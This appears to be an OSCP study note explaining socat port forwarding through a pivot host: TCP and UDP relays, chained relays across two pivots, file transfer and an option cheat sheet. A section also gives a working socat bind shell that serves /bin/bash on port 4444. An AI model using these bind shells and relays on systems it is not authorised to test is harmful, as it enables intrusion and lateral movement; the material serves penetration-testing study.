# Port Forwarding with Linux

## When

A Linux host you control can reach a service that you cannot reach directly, and you need to relay traffic through it. No SSH on the host, or SSH is not usable.

> **This is not the first choice.** [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]] is: a static binary you upload, no `socat` needed on the target, no `proxychains`, and `nmap`/`nxc` reach the internal IPs directly. Use `socat` when it is **already installed** on the pivot and you need one port — it is faster to type than a tunnel.

> `socat` is on Kali by default, but it is **not** on every target. Check `which socat` on the pivot before planning around it.

## Goal

Make the host listen on a port and forward everything it receives to another destination, so your tool can talk to the service as if it were local.

## How it works

`socat` opens two addresses and connects them: everything read from the first is written to the second, and back.

```text
your tool  →  pivot:<listen-port>  →  socat  →  <target>:<target-port>
```

> The destination is resolved **by the pivot**, not by your machine. `127.0.0.1` in the second address is the pivot's own loopback.

## Enumeration

```shell
ip addr          # interfaces
ip route         # routing
ss -ntplu        # listening ports
```

> Before forwarding anything, confirm which interfaces the host has and which subnets it can reach.

```shell
which socat
```

> `socat` is **not installed by default** on many distributions. Check before planning around it. If it is missing, use SSH (`-L`), Chisel, or Ligolo-ng instead.

## Socat

### Relay a TCP port

```shell
socat -ddd TCP-LISTEN:<local-port>,fork TCP:<target-ip>:<target-port>
```

> `fork` handles more than one connection at a time. Without it, socat serves one connection and exits. `-ddd` is verbose: useful the first time, noisy afterwards.

```shell
socat TCP-LISTEN:8080,fork,reuseaddr TCP:10.10.10.20:80
```

> Anything sent to port `8080` on this host is forwarded to `10.10.10.20:80`. `reuseaddr` lets you restart the relay without waiting for the socket to leave `TIME_WAIT`.

### Restrict to loopback

```shell
socat TCP-LISTEN:8080,fork,bind=127.0.0.1 TCP:10.10.10.20:80
```

> `TCP-LISTEN` binds to **all interfaces by default**, so `bind=0.0.0.0` is redundant. The useful variant is the opposite: `bind=127.0.0.1` keeps the relay reachable only from the pivot itself, which is what you want when you reach it through an SSH tunnel or a SOCKS proxy.

### Relay UDP

```shell
socat UDP-LISTEN:161,fork,reuseaddr UDP:10.10.10.20:161
```

> Same idea for UDP: SNMP, DNS, TFTP. `fork` works with UDP too, but it forks per source address, so a scanner that changes source port creates many children. Add `reuseaddr`.

### Chain two relays across two pivots

```shell
# on pivot2, which can reach the service on its own loopback
socat TCP-LISTEN:9000,fork,reuseaddr TCP:127.0.0.1:445
```

```shell
# on pivot1, which can reach pivot2 but not the service
socat TCP-LISTEN:9000,fork,reuseaddr TCP:<pivot2-ip>:9000
```

```shell
# from your machine
smbclient -L //<pivot1-ip> -p 9000 -N
```

> Two relays are needed only when there are **two pivots**: you reach pivot1, pivot1 reaches pivot2, and the service is on pivot2's loopback. With a single pivot, one relay is enough — do not add a second hop for nothing.

> This is not a "reverse" connection: your tool still initiates everything. A genuinely reverse case is a shell where the target connects back to you, which is a different technique.

### Execute a command on connect

```shell
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

> Gives a shell to whoever connects to port 4444. `pty` allocates a pseudo-terminal, so you get job control and a usable prompt. This is the classic socat bind shell.

```shell
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:"bash -li",pty,stderr,setsid,sigint,sane
```

> `-l` is a login shell, `-i` interactive. Combined as `-li`.

### Send a file

```shell
# receiver
socat TCP-LISTEN:9000,reuseaddr,fork OPEN:<file>,creat,append
```

```shell
# sender
socat TCP:<receiver-ip>:9000 OPEN:<file>
```

> `OPEN:<file>` is the address type for a file; a bare filename works too (`socat TCP:<ip>:9000 <file>`). There is no `FILE:` address in socat.

> `creat,append` on the receiver creates the file if missing and appends, so a retried transfer does not truncate what already arrived.

## Useful options

```text
TCP-LISTEN:<port>     listen on TCP
UDP-LISTEN:<port>     listen on UDP
fork                  handle multiple connections (one child each)
reuseaddr             allow rebinding a port in TIME_WAIT
bind=<ip>             bind to a specific interface (default: all)
EXEC:<command>        run a command for each connection
pty                   allocate a pseudo-terminal
stderr                send stderr to the client
setsid                new session, so the shell survives
sigint, sane          terminal handling for an interactive shell
OPEN:<file>,creat     write to a file
OPEN:<file>           read from a file
-ddd                  verbose
```

## Common mistakes

```text
No fork                     → one connection, then socat exits
No reuseaddr                → "address already in use" on restart
socat not installed         → check `which socat` before planning around it
FILE:<file>                 → not a socat address, use OPEN:<file>
bind=0.0.0.0                → redundant, all interfaces is the default
Two relays with one pivot   → one relay is enough, the second hop adds nothing
Destination is 127.0.0.1    → that is the pivot's loopback, not yours
Relay up but nothing answers → the pivot cannot reach the target: test with `nc -zv` first
```

## Next

| Finding | Go to |
| --- | --- |
| Port reachable through the relay | run the tool against `127.0.0.1:<local-port>` |
| Need a full subnet, not one port | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] |
| socat not installed | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng\|Ligolo-ng]] — the default choice |
| SSH available | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling\|SSH Tunneling]] |
| HTTP only egress | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling\|HTTP Tunneling]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Playbook|Playbook]]
- [[OSCP/TTP/🔀 Lateral Movement/Checklist|Checklist]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Socat|Socat]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling|SSH Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/Tools/Ligolo-ng|Ligolo-ng]]

## References

- https://man7.org/linux/man-pages/man1/socat.1.html
